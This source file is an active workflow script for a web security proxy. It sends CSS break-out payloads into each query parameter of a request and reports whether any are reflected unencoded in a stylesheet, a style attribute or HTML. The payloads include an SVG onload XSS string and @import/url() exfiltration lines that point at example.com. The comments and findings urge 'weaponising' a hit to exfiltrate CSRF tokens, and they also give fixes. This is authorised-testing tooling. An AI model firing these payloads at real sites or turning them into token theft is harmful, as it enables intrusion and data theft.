/**
 * ============================================================================
 *  ACTIVE WORKFLOW — CSS Injection Prober
 * ============================================================================
 *  WHAT IT DOES
 *    For the selected request, injects a small set of CSS break-out canaries
 *    into each query parameter (one at a time), re-sends, and checks whether the
 *    RAW payload survives UN-encoded inside a CSS context in the response:
 *      - inside a <style>...</style> block        -> can inject selectors/@import
 *      - inside a style="..." attribute           -> can break the attribute
 *      - the payload CLOSED </style> and reached HTML -> escalates to XSS
 *    It reports which break-out worked so you know the next payload to try.
 *
 *    Proves REFLECTION + CONTEXT automatically; you then weaponise (attribute-
 *    selector exfiltration, @import to your collaborator, </style><script>).
 *
 *  HOW TO RUN
 *    Right-click a request in HTTP History / Replay -> Run workflow ->
 *    CSS Injection Prober.  Build: Active Start -> Javascript(this) -> Active End.
 *
 *  ⚠ Only against authorised targets. Canaries are benign and non-persistent;
 *    the @import / url() point at example.com, not a live collaborator.
 *
 *  @param {HttpInput} input   - { request, response }
 *  @param {SDK} sdk
 * ============================================================================
 */
export async function run({ request }, sdk) {
  if (!request) { sdk.console.log("CSS Injection Prober: no request."); return; }

  const rid = Math.random().toString(36).slice(2, 8);
  const marker = `cssi${rid}`;

  // Each payload tries a different CSS break-out; `marker` lets us find it.
  const payloads = [
    `${marker}{}`,                                   // brace -> are we in a stylesheet?
    `${marker}}body{background:red}/*`,              // close a rule, inject our own
    `${marker}";}@import url(//example.com/${rid});/*`, // attribute + @import exfil
    `${marker}</style><svg onload=alert(${rid})>`,   // break out of <style> to HTML -> XSS
    `red;background:url(//example.com/${rid})//${marker}`, // url() exfil inside a value
  ];

  const bodyToString = (body) => {
    if (!body) return "";
    try { if (typeof body.toText === "function") return body.toText(); } catch (e) {}
    try { if (typeof body.toRaw === "function") return sdk.asString(body.toRaw()); } catch (e) {}
    try { return sdk.asString(body); } catch (e) {}
    return String(body);
  };

  // Inject `payload` into a single query parameter and send (same approach as
  // the XSS prober, so behaviour is consistent across active workflows).
  const sendWithParam = async (paramName, payload) => {
    const spec = request.toSpec();
    const query = request.getQuery() || "";
    const parts = query.split("&").filter(Boolean);
    let replaced = false;
    const rebuilt = parts.map((p) => {
      const eq = p.indexOf("=");
      const name = eq === -1 ? p : p.slice(0, eq);
      if (name === paramName) { replaced = true; return name + "=" + encodeURIComponent(payload); }
      return p;
    });
    if (!replaced) rebuilt.push(paramName + "=" + encodeURIComponent(payload));
    const newQuery = rebuilt.join("&");
    try { spec.setQuery(newQuery); }
    catch (e) { try { spec.setPath(request.getPath() + "?" + newQuery); } catch (e2) {} }
    return sdk.requests.send(spec);
  };

  // Where did the marker land?  CSS context, or escaped out to HTML?
  const classify = (body, payload) => {
    const i = body.indexOf(marker);
    if (i === -1) return null;
    const before = body.slice(Math.max(0, i - 160), i);
    // Did a </style> in our payload actually close the block (HTML now)?
    if (payload.includes("</style>") && body.indexOf("</style><svg") !== -1) return "escaped <style> -> HTML/JS (XSS)";
    const openStyle = before.toLowerCase().lastIndexOf("<style");
    const closeStyle = before.toLowerCase().lastIndexOf("</style");
    if (openStyle !== -1 && openStyle > closeStyle) return "inside <style> block";
    if (/style\s*=\s*(["'])[^"']*$/i.test(before)) return "inside style= attribute";
    if (/(url\s*\(|@import)[^;{}]*$/i.test(before)) return "inside url()/@import";
    return null; // reflected, but not in a CSS context -> not this bug
  };

  const query = request.getQuery() || "";
  const paramNames = query.split("&").filter(Boolean)
    .map((p) => (p.indexOf("=") === -1 ? p : p.slice(0, p.indexOf("="))));
  if (!paramNames.length) {
    sdk.console.log("CSS Injection Prober: no query parameters to test.");
    return;
  }

  let proven = false;
  for (const name of paramNames) {
    for (const payload of payloads) {
      let res;
      try { res = await sendWithParam(name, payload); } catch (e) { continue; }
      const body = bodyToString(res.response.getBody());
      if (!body) continue;

      const rawReflected = body.indexOf(payload) !== -1 || body.indexOf(marker) !== -1;
      if (!rawReflected) continue;
      const ctx = classify(body, payload);
      if (!ctx) continue;

      proven = true;
      const isXss = ctx.includes("XSS");
      sdk.console.log(`[CSS-Injection] param "${name}" -> ${ctx} with: ${payload}`);
      await sdk.findings.create({
        title: isXss
          ? `CSS injection escalates to XSS — param "${name}"`
          : `CSS injection confirmed — param "${name}" (${ctx})`,
        description:
          `Parameter "${name}" on ${request.getMethod()} ${request.getPath()} (${request.getHost()}) ` +
          `reflected a CSS break-out payload UN-encoded:\n  ${payload}\nResult: ${ctx}\n\n` +
          (isXss
            ? `The </style> break-out reached HTML, so this is XSS — confirm execution in a ` +
              `browser and prove each context (payloads/xss/).`
            : `Weaponise it: attribute-selector + url() to exfiltrate secrets rendered on the ` +
              `page (CSRF tokens, partial inputs), or @import to pull attacker CSS. See ` +
              `payloads/xss/ and the vulnerabilities/xss.md explainer.`) +
          `\n\nFix: CSS-context output encoding; never build <style>, style= or url() from ` +
          `untrusted input; strict CSP (style-src). (CWE-79 / CWE-116)`,
        reporter: "Active: CSS Injection Prober",
        request: res.request,
      });
      break; // next parameter
    }
  }

  if (!proven) sdk.console.log("CSS Injection Prober: no CSS-context reflection found. Try body/path params and payloads/xss/.");
}
